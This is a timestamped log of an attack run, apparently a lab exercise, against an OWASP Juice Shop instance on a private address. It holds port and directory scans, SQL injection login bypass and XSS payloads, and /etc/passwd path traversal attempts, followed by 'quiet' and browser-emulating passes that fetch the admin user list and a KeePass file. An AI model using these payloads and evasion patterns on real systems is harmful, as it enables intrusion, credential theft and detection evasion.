# JUICE SHOP LAB RUN — PASS 1 (LOUD/'NORMAL')
2026-12-02T23:28:10Z [START] pass 1 — loud pass, tool-driven
2026-12-02T23:28:10Z [CONNECT] curl fingerprint of http://10.0.0.100
HTTP 200 bytes 9984
2026-12-02T23:28:23Z [SCAN] nmap -p- -sV -sC -T4 --min-rate 1000 10.0.0.100
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-02 18:28 -0500
Nmap scan report for 10.0.0.100
Host is up (0.0043s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 8c:39:d9:73:d3:9d:20:3a:d5:d2:e3:c1:b0:e4:95:58 (ECDSA)
|_  256 0d:fc:dc:31:3c:42:df:82:f5:2e:e7:c6:95:ea:3d:f6 (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
| http-robots.txt: 1 disallowed entry 
|_/ftp
|_http-cors: HEAD GET POST PUT DELETE PATCH
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: OWASP Juice Shop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 14.14 seconds
2026-12-02T23:28:47Z [DIRBUST] ffuf -u http://10.0.0.100/FUZZ -w common.txt -mc 200,204,301,302,307,401,403,405
.ssh                    [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 143ms]
_code                   [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 169ms]
.rhosts                 [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 171ms]
.htpasswd               [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 199ms]
.cache                  [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 204ms]
.subversion             [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 212ms]
.mysql_history          [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 277ms]
.htaccess               [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 293ms]
.bashrc                 [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 308ms]
                        [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 322ms]
_ajax                   [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 341ms]
.passwd                 [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 343ms]
.sh_history             [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 362ms]
.perf                   [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 392ms]
.listing                [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 410ms]
.listings               [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 426ms]
.svn/entries            [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 464ms]
_assets                 [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 465ms]
.config                 [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 465ms]
.bash_history           [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 491ms]
.profile                [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 507ms]
.svn                    [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 574ms]
_adm                    [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 573ms]
.git/HEAD               [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 711ms]
.history                [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 741ms]
_baks                   [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 763ms]
.swf                    [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 766ms]
@                       [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 771ms]
.cvsignore              [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 795ms]
.cvs                    [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 815ms]
.forward                [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 847ms]
.web                    [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 856ms]
_archive                [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 887ms]
_backup                 [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 887ms]
_admin                  [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 906ms]
_borders                [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 926ms]
.hta                    [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 926ms]
_catalogs               [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 980ms]
_cache                  [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 998ms]
_                       [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 1015ms]
_common                 [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 886ms]
_conf                   [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 876ms]
_config                 [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 894ms]
_css                    [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 887ms]
_data                   [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 899ms]
_database               [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 895ms]
_db_backups             [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 857ms]
_derived                [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 844ms]
_dev                    [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 855ms]
_dummy                  [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 868ms]
_files                  [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 880ms]
_flash                  [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 880ms]
_fpclass                [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 882ms]
_images                 [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 851ms]
_img                    [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 850ms]
_inc                    [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 862ms]
_include                [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 840ms]
_includes               [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 861ms]
_install                [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 897ms]
_js                     [Status: 200, Size: 9984, Words: 474, Lines: 34, Duration: 893ms]
== /ftp listing ==
2026-12-02T23:29:04Z [ATTACK] GET /ftp (directory listing)
href="."
href="ftp"
href="ftp/quarantine"
href="ftp/acquisitions.md"
href="ftp/announcement_encrypted.md"
href="ftp/coupons_2013.md.bak"
href="ftp/eastere.gg"
href="ftp/encrypt.pyc"
href="ftp/incident-support.kdbx"
href="ftp/legal.md"
== robots ==
2026-12-02T23:29:04Z [ATTACK] GET /robots.txt
User-agent: *
Disallow: /ftp== challenges api ==
2026-12-02T23:29:04Z [ATTACK] GET /api/Challenges
HTTP 200 bytes 67777
{"status":"success","data":[{"id":1,"key":"passwordHashLeakChallenge","name":"Password Hash Leak","category":"Sensitive Data Exposure","tags":null,"description":"Obtain the password (hash) of the curr
== SQLi login admin'-- ==
2026-12-02T23:29:04Z [ATTACK] POST /rest/user/login SQLi admin\x27--
Invalid email or password.
HTTP 401

== XSS in search ==
2026-12-02T23:29:04Z [ATTACK] GET /rest/products/search?q=<script>alert(1)</script>
HTTP 200 bytes 30
0
== score board ==
2026-12-02T23:29:04Z [ATTACK] GET /#/score-board
HTTP 200
== ftp traversal ==
2026-12-02T23:29:04Z [ATTACK] GET /ftp/..%2f..%2f..%2fetc%2fpasswd
HTTP 400 bytes 166
<html>
<head><title>400 Bad Request</title></head>
<body>
<center><h1>400 Bad Request</h1></center>
<hr><center>nginx/1.18.0 (Ubuntu)</center>
</body>
</html>
== SQLi ' OR 1=1-- ==
2026-12-02T23:29:22Z [ATTACK] POST /rest/user/login SQLi \x27 OR 1=1--
HTTP 200
{"authentication":{"token":"[JWT REDACTED]
== double-encoded traversal ==
2026-12-02T23:29:22Z [ATTACK] GET /ftp/..%252f..%252f..%252fetc%252fpasswd
HTTP 403 bytes 1935
<html>
  <head>
    <meta charset='utf-8'> 
    <title>Error: Only .md and .pdf files are allowed!</title>
    <style>* {
  margin: 0;
  padding: 0;
 
== download ftp file ==
2026-12-02T23:29:22Z [ATTACK] GET /ftp/acquisitions.md
HTTP 200 bytes 909
# Planned Acquisitions

> This document is confidential! Do not distribute!

Our company plans to acquire several compet
== rest/admin probe ==
2026-12-02T23:29:22Z [ATTACK] GET /rest/admin
<html>
  <head>
    <meta charset='utf-8'> 
    <title>Error: Unexpected path: /rest/admin</title>
    <style>* {
  margin: 0;
  padding: 0;
  outline: 0;
}

body {
  padding: 80px 100px;
  font: 13px
== api/Users probe ==
2026-12-02T23:29:22Z [ATTACK] GET /api/Users
<html>
  <head>
    <meta charset='utf-8'> 
    <title>UnauthorizedError: No Authorization header was found</title>
    <style>* {
  margin: 0;
  padding: 0;
  outline: 0;
}

body {
  padding: 80px 102026-12-02T23:29:22Z [END] pass 1 complete

# PASS 2 (QUIET/PASSIVE) — no scanners, human pacing, token reuse
2026-12-02T23:40:06Z [PASS2] homepage browse -> HTTP 200 bytes 9984
2026-12-02T23:40:13Z [PASS2] product search (normal term) -> HTTP 200 bytes 994
2026-12-02T23:40:22Z [PASS2] read challenges api (known path) -> HTTP 200 bytes 67774
2026-12-02T23:40:29Z [PASS2] own account details (authed) -> HTTP 200 bytes 8566
2026-12-02T23:40:33Z [PASS2] quiet admin read: user list -> HTTP 200 bytes 6619
2026-12-02T23:40:42Z [PASS2] browse a product page -> HTTP 200 bytes 529
2026-12-02T23:40:54Z [PASS2] quiet file read (known path) -> HTTP 200 bytes 909
2026-12-02T23:41:05Z [PASS2] quiet file read (keepass db) -> HTTP 200 bytes 3246
2026-12-02T23:41:17Z [PASS2] logout-adjacent page view -> HTTP 200 bytes 9984
2026-12-02T23:41:27Z [PASS2] END

# PASS 3 (BROWSER-EMULATION) — referer chains, keep-alive, burst+read pacing
2026-12-02T23:45:16Z [PASS3] GET / -> 200 (3242b) referer=-
2026-12-02T23:45:17Z [PASS3] GET /styles.css -> 200 (157528b) referer=http://10.0.0.100/
2026-12-02T23:45:18Z [PASS3] GET /polyfills.js -> 200 (34585b) referer=http://10.0.0.100/
2026-12-02T23:45:19Z [PASS3] GET /scripts.js -> 200 (20700b) referer=http://10.0.0.100/
2026-12-02T23:45:19Z [PASS3] GET /main.js -> 200 (1242633b) referer=http://10.0.0.100/
2026-12-02T23:45:20Z [PASS3] GET /rolldown-runtime-BoHGiXSq.js -> 200 (250b) referer=http://10.0.0.100/
2026-12-02T23:45:21Z [PASS3] GET /chunk-DBPdFzgj.js -> 200 (2458b) referer=http://10.0.0.100/
2026-12-02T23:45:21Z [PASS3] GET /chunk-Cv2YgWUq.js -> 200 (367621b) referer=http://10.0.0.100/
2026-12-02T23:45:22Z [PASS3] GET /chunk-1qQQGal7.js -> 200 (148929b) referer=http://10.0.0.100/
2026-12-02T23:45:23Z [PASS3] GET /assets/public/favicon_js.ico -> 200 (15086b) referer=http://10.0.0.100/
2026-12-02T23:45:41Z [PASS3] GET /rest/products/search?q=shirt -> 200 (994b) referer=http://10.0.0.100/#/search
2026-12-02T23:45:51Z [PASS3] GET /rest/user/authentication-details -> 200 (8566b) referer=http://10.0.0.100/#/profile
2026-12-02T23:46:03Z [PASS3] GET /api/Users -> 200 (6619b) referer=http://10.0.0.100/#/administration
2026-12-02T23:46:18Z [PASS3] GET /ftp/incident-support.kdbx -> 200 (3246b) referer=-
2026-12-02T23:46:18Z [PASS3] END
